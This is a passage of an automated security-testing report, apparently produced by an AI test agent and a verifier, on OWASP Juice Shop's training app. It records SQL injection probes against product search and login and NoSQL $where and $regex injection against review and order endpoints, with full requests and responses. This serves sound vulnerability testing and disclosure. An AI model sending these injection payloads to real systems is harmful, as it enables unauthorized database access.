HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

Visible text: Error: ⟦SQLITE_ERROR: near "'%'": syntax error⟧ OWASP Juice Shop (Express ^4.22.1) 500 Error: SQLITE_ERROR: near "'%'": syntax error
```

**Attack · step 5** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 7** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 9** (syntax break "'") · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
input, decoded: apple'
engine error: yes
```

```http
GET /rest/products/search?q=⟦apple%27⟧ HTTP/1.1

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

Visible text: Error: ⟦SQLITE_ERROR: near "'%'": syntax error⟧ OWASP Juice Shop (Express ^4.22.1) 500 Error: SQLITE_ERROR: near "'%'": syntax error
```

**Attack · step 11** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 13** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/search` as code.
- **Test** — Recorded 14 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/search
Responses  baseline 200, 1617 B; crafted 500 · 200 · 500, 982 B

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"

experiment check: the controls stopped at step 18, where control 'true #1' got an engine error that is not a column-count error, so another column count cannot help and the remaining ones were not tried
```

</details>

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-005-997848a4a47ec862-exchanges.json`, `evidence/T-005-997848a4a47ec862-poc.har`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-005](../assessment/appsec-assessment-juice-shop-standard.html#t-005) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/search.ts|CWE-89`

<a id="t-013"></a>
#### 🟥 T-013 · SQL injection in login credential lookup — routes/login.ts:34

**Verified** · confidence medium · 🔴 Critical, unchanged

**What the test showed:** A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-013)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-22 22:21 UTC | [F-013](../assessment/appsec-assessment-juice-shop-standard.html#t-013) |

**What the test showed:** SQL injection through email, because only a syntax break in email makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 4, 10: no engine error; balanced '"', steps 6, 12: no engine error; balanced '`', steps 8, 14: no engine error; syntax break "'", steps 3, 9: engine error; syntax break '"', steps 5, 11: no engine error; syntax break '`', steps 7, 13: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **4** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **5** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **6** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **7** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **8** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **9** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **10** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **11** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **12** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **13** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **14** | `POST /rest/user/login` | anonymous | 401, 26 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-013-9c40a0e919530b52-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 5, 6, 7, 8, 11, 12, 13, 14.

```text
Test agent's account: Sending a single apostrophe in the login email field breaks the backend SQL query with a server error, while the same apostrophe balanced with a second one (closing the literal validly) returns a normal failed-login response. This confirms the email value is concatenated unescaped into the raw SQL statement at routes/login.ts:34, letting an attacker close the string literal and alter the WHERE cl…
```

**Attack · step 3** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Unbalanced single quote in email causes backend SQL error (status 500)
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf94bec728@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 4** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Balanced quotes in email (escaped literal) return normal failed-login (status 401), ruling out a coincidental error
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf94bec728@example.com''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 9** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Repeat of the unbalanced-quote probe, same SQL error (status 500)
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf94bec728@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 10** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat of the balanced-quote control, same normal 401
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf94bec728@example.com''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf94bec728@example.com\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 8** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf94bec728@example.com``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 12** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf94bec728@example.com\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 14** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf94bec728@example.com``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 5** (syntax break '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf94bec728@example.com\⟧"⟦"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 7** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf94bec728@example.com`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 11** (syntax break '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf94bec728@example.com\⟧"⟦"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 13** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf94bec728@example.com`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/user/login` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/user/login
Responses  crafted 500 · 401

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"
```

</details>

Cross-run key `routes/login.ts|CWE-89` · files: `evidence/T-013-9c40a0e919530b52-exchanges.json`, `evidence/T-013-9c40a0e919530b52-poc.har`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-013](../assessment/appsec-assessment-juice-shop-standard.html#t-013) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/login.ts|CWE-89`

### NoSQL injection

<a id="t-033"></a>
#### 🟥 T-033 · NoSQL $where injection in product reviews — routes/showProductReviews.ts:36

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report | Evidence review |
| --- | --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2026-12-22 22:22 UTC | [F-033](../assessment/appsec-assessment-juice-shop-standard.html#t-033) | 2 open evidence issues |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 11, 16: an object with 7 fields; true condition, steps 12, 14, 17, 19: an object with 7 fields; false condition, steps 13, 15, 18, 20: 200, a different answer. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1%27/reviews` | anonymous | 500, 2572 bytes |
| 7 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 8 | `GET /rest/products/1%27%20%26%26%20%28354070%3D%3D%3D354070%29%20%26%26%20%271%27%3D%3D%2…` | anonymous | 500, 2552 bytes |
| **11** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **12** | `GET /rest/products/1%20%26%26%20%28774940%3D%3D%3D774940%29/reviews` | anonymous | 200, 395 bytes |
| **13** | `GET /rest/products/1%20%26%26%20%28774940%3D%3D%3D781301%29/reviews` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/1%20%26%26%20%28781301%21%3D%3D774940%29/reviews` | anonymous | 200, 395 bytes |
| **15** | `GET /rest/products/1%20%26%26%20%28781301%21%3D%3D781301%29/reviews` | anonymous | 200, 30 bytes |
| **16** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **17** | `GET /rest/products/1%20%26%26%20%28774940%3D%3D%3D774940%29/reviews` | anonymous | 200, 395 bytes |
| **18** | `GET /rest/products/1%20%26%26%20%28774940%3D%3D%3D781301%29/reviews` | anonymous | 200, 30 bytes |
| **19** | `GET /rest/products/1%20%26%26%20%28781301%21%3D%3D774940%29/reviews` | anonymous | 200, 395 bytes |
| **20** | `GET /rest/products/1%20%26%26%20%28781301%21%3D%3D781301%29/reviews` | anonymous | 200, 30 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-033-361c397fbc5577f7-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out mark 1, which is not in the URL-decoded request of step 12; mark 2, which is not in the URL-decoded request of step 13. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 14, 15, 16, 17, 18, 19, 20.

```text
Test agent's account: An unauthenticated attacker injects a JS boolean predicate into the id segment of GET /rest/products/:id/reviews, unsanitized in a MongoDB $where clause. A true predicate returns the full reviews list; a false predicate returns empty, proving attacker-controlled server-side JS evaluation.
```

**Normal request · step 11** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Baseline request for product 1 reviews (unauthenticated)
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"X292BETASx87HeWyA","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"Pj3MBAPk369PahbxH","liked":true}]}
```

**Attack · step 12** · `GET /rest/products/1%20%26%26%20%28774940%3D%3D%3D774940%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Inject always-true JS predicate (774940===774940) into id parameter
```

```http
GET /rest/products/1 && (774940===774940)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"X292BETASx87HeWyA","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"Pj3MBAPk369PahbxH","liked":true}]}
```

**Outcome · step 13** · `GET /rest/products/1%20%26%26%20%28774940%3D%3D%3D781301%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Inject always-false JS predicate (774940===781301): reviews suppressed
⟦"data":[]⟧: Empty array only on false predicate
```

```http
GET /rest/products/1 && (774940===781301)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success",⟦"data":[]⟧}
```

**Normal request · step 16** (baseline input) · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"X292BETASx87HeWyA","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"Pj3MBAPk369PahbxH","liked":true}]}
```

**Attack · step 14** (true condition, second form) · `GET /rest/products/1%20%26%26%20%28781301%21%3D%3D774940%29/reviews` as anonymous → 200, 395 bytes

```text
Compared with the false condition, second form in step 15: same status 200; 12 of 13 JSON values differ, e.g. /data/0/message: absent → "One of my favorites!"; /data/0/author: absent → "admin@juice-sh.op".
```

```http
GET /rest/products/1%20%26%26%20%28781301%21%3D%3D774940%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"X292BETASx87HeWyA","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"Pj3MBAPk369PahbxH","liked":true}]}
```

**Attack · step 15** (false condition, second form) · `GET /rest/products/1%20%26%26%20%28781301%21%3D%3D781301%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 11: same status 200; 12 of 13 JSON values differ, e.g. /data/0/message: "One of my favorites!" → absent; /data/0/author: "admin@juice-sh.op" → absent.
```

```http
GET /rest/products/1%20%26%26%20%28781301%21%3D%3D781301%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 17** (true condition) · `GET /rest/products/1%20%26%26%20%28774940%3D%3D%3D774940%29/reviews` as anonymous → 200, 395 bytes

```text
Compared with the false condition in step 18: same status 200; 12 of 13 JSON values differ, e.g. /data/0/message: absent → "One of my favorites!"; /data/0/author: absent → "admin@juice-sh.op".
```

```http
GET /rest/products/1%20%26%26%20%28774940%3D%3D%3D774940%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"X292BETASx87HeWyA","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"Pj3MBAPk369PahbxH","liked":true}]}
```

**Attack · step 18** (false condition) · `GET /rest/products/1%20%26%26%20%28774940%3D%3D%3D781301%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 11: same status 200; 12 of 13 JSON values differ, e.g. /data/0/message: "One of my favorites!" → absent; /data/0/author: "admin@juice-sh.op" → absent.
```

```http
GET /rest/products/1%20%26%26%20%28774940%3D%3D%3D781301%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 19** (true condition, second form) · `GET /rest/products/1%20%26%26%20%28781301%21%3D%3D774940%29/reviews` as anonymous → 200, 395 bytes

```text
Compared with the false condition, second form in step 20: same status 200; 12 of 13 JSON values differ, e.g. /data/0/message: absent → "One of my favorites!"; /data/0/author: absent → "admin@juice-sh.op".
```

```http
GET /rest/products/1%20%26%26%20%28781301%21%3D%3D774940%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"X292BETASx87HeWyA","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"Pj3MBAPk369PahbxH","liked":true}]}
```

**Attack · step 20** (false condition, second form) · `GET /rest/products/1%20%26%26%20%28781301%21%3D%3D781301%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 11: same status 200; 12 of 13 JSON values differ, e.g. /data/0/message: "One of my favorites!" → absent; /data/0/author: "admin@juice-sh.op" → absent.
```

```http
GET /rest/products/1%20%26%26%20%28781301%21%3D%3D781301%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/:id/reviews` as code.
- **Test** — Recorded 13 HTTP responses, including responses to true and false conditions. Request entries without a recorded response: 1.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/:id/reviews
Template   1 && {{predicate}}
Responses  baseline 200, 395 B; crafted 500 · 500, 2552 B · 200, 395 B · 200, 30 B

the agent said: "The id path parameter is concatenated unsanitized into a MongoDB $where JS predicate (this.product == <id>) without quoting, so injecting always-true/always-false JS predicates changes whether the reviews array is empty."
```

</details>

Cross-run key `routes/showproductreviews.ts|CWE-943` · files: `evidence/T-033-361c397fbc5577f7-exchanges.json`, `evidence/T-033-361c397fbc5577f7-poc.har` · [test details](#details-t-033)

<a id="t-092"></a>
#### 🟥 T-092 · NoSQL operator injection in review update — routes/updateProductReviews.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟡 Medium, unchanged | CWE-943 · injection | not-reviewed | 2026-12-22 22:29 UTC | [F-092](../assessment/appsec-assessment-juice-shop-standard.html#t-092) |

**What the test showed:** NoSQL injection through id, because only a syntax break in id makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced '$regex', steps 7, 9: no engine error; syntax break '$regex', steps 6, 8: engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `GET /rest/products/1/reviews` | account-1 | 200, 399 bytes |
| **6** | `PATCH /rest/products/reviews` | account-1 | 500, 2673 bytes |
| **7** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| **8** | `PATCH /rest/products/reviews` | account-1 | 500, 2673 bytes |
| **9** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-092-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 6, whose answer is withheld or not kept; the excerpt of step 7, whose answer is withheld or not kept; the excerpt of step 8, whose answer is withheld or not kept; the excerpt of step 9, whose answer is withheld or not kept.

```text
Test agent's account: An authenticated user sent a crafted id object as the review-update filter; injecting a MongoDB $regex operator with unbalanced syntax caused a backend engine error, while the balanced counterpart succeeded, proving the id field is interpreted as a raw MongoDB query operator rather than a literal identifier — the same unsanitized sink (line 18) that allows $ne-style injection to match and overwri…
```

**Attack · step 6** · `PATCH /rest/products/reviews` as account-1 → 500, 2673 bytes

```text
Test agent: PATCH with unbalanced $regex operator in id field
Verifier's observation: engine error
⟦"id":{"$regex":"(vrf30acb6bab028b72c"}⟧: unbalanced regex operator injected into id filter
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf30acb6ba injected review update",⟦"id":{"$regex":"(vrf30acb6bab028b72c"}⟧}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: Same request with balanced $regex operator
Verifier's observation: no engine error
⟦"id":{"$regex":"vrf30acb6bab028b72c"}⟧: balanced counterpart causing no engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf30acb6ba injected review update",⟦"id":{"$regex":"vrf30acb6bab028b72c"}⟧}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 8** · `PATCH /rest/products/reviews` as account-1 → 500, 2673 bytes

```text
Test agent: Repeat of unbalanced $regex control
Verifier's observation: engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf30acb6ba injected review update","id":{"$regex":"(vrf30acb6bab028b72c"}}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 9** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: Repeat of balanced $regex control
Verifier's observation: no engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf30acb6ba injected review update","id":{"$regex":"vrf30acb6bab028b72c"}}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 5 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   PATCH /rest/products/reviews
Responses  crafted 500 · 200

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"
```

</details>

Cross-run key `routes/updateproductreviews.ts|CWE-943` · files: `evidence/T-092-exchanges.json`, `evidence/T-092-poc.har` · [test details](#details-t-092)

<a id="t-034"></a>
#### 🟦 T-034 · NoSQL $where injection in order tracking — routes/trackOrder.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-943 · injection | clear | 2026-12-22 22:26 UTC | [F-034](../assessment/appsec-assessment-juice-shop-standard.html#t-034) |

Runtime test: no result. No proof: the test ran, but the true and false conditions got the same answer, so the answer does not show the injected condition.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `GET /rest/track-order/nonexistentorder123%27` | anonymous | 500, 2564 bytes |
| 7 | `GET /rest/track-order/nonexistentorder123` | anonymous | 200, 63 bytes |
| 8 | `GET /rest/track-order/x%27%20%7C%7C%20%271%27%3D%3D%271` | anonymous | 200, 920 bytes |
| 9 | `GET /rest/track-order/x%27%20%7C%7C%20%271%27%3D%3D%272` | anonymous | 200, 57 bytes |
| 10 | `GET /rest/track-order/nonexistentorder123` | anonymous | 200, 63 bytes |
| 11 | `GET /rest/track-order/x%27%20%7C%7C%20%271%27%3D%3D%271` | anonymous | 200, 920 bytes |
| 12 | `GET /rest/track-order/x%27%20%7C%7C%20%271%27%3D%3D%272` | anonymous | 200, 57 bytes |
| **16** | `GET /rest/track-order/nonexistentorder123` | anonymous | 200, 63 bytes |
| **17** | `GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593026%3D%3D%3D593026%29%20%26…` | anonymous | 200, 96 bytes |
| **18** | `GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593026%3D%3D%3D593834%29%20%26…` | anonymous | 200, 96 bytes |
| **19** | `GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593834%21%3D%3D593026%29%20%26…` | anonymous | 200, 96 bytes |
| **20** | `GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593834%21%3D%3D593834%29%20%26…` | anonymous | 200, 96 bytes |
| **21** | `GET /rest/track-order/nonexistentorder123` | anonymous | 200, 63 bytes |
| **22** | `GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593026%3D%3D%3D593026%29%20%26…` | anonymous | 200, 96 bytes |
| **23** | `GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593026%3D%3D%3D593834%29%20%26…` | anonymous | 200, 96 bytes |
| … | 3 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-034-fa6014f3cb646d79-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 16** (baseline input) · `GET /rest/track-order/nonexistentorder123` as anonymous → 200, 63 bytes

```text
the selected text in the answer: yes
```

```http
GET /rest/track-order/nonexistentorder123 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","⟦data⟧":[{"orderId":"nonexistentorder123"}]}
```

**Normal request · step 21** (baseline input) · `GET /rest/track-order/nonexistentorder123` as anonymous → 200, 63 bytes

```text
the selected text in the answer: yes
```

```http
GET /rest/track-order/nonexistentorder123 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","⟦data⟧":[{"orderId":"nonexistentorder123"}]}
```

**Attack · step 17** (true condition) · `GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593026%3D%3D%3D593026%29%20%26…` as anonymous → 200, 96 bytes

```text
the selected text in the answer: yes
